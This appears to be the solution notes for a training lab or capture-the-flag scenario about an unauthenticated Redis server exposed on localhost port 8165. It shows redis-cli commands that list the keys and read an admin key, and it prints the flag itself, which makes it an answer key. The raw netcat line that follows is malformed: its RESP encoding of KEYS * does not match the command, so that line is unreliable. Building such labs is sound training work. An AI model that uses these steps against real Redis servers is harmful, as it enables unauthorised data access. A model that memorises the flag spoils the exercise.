# Scenario 165 — Redis without auth

The container relays host port 8165 -> internal redis 6379 via socat, so any
Redis client works directly:

```bash
redis-cli -h localhost -p 8165 PING               # PONG
redis-cli -h localhost -p 8165 KEYS '*'           # admin:flag
redis-cli -h localhost -p 8165 GET admin:flag     # FLAG{62474544522394f0f2eae87364f98745}
```
Or with raw netcat:
```
printf '*1\r\n$4\r\nKEYS\r\n*\r\n' | nc localhost 8165
```
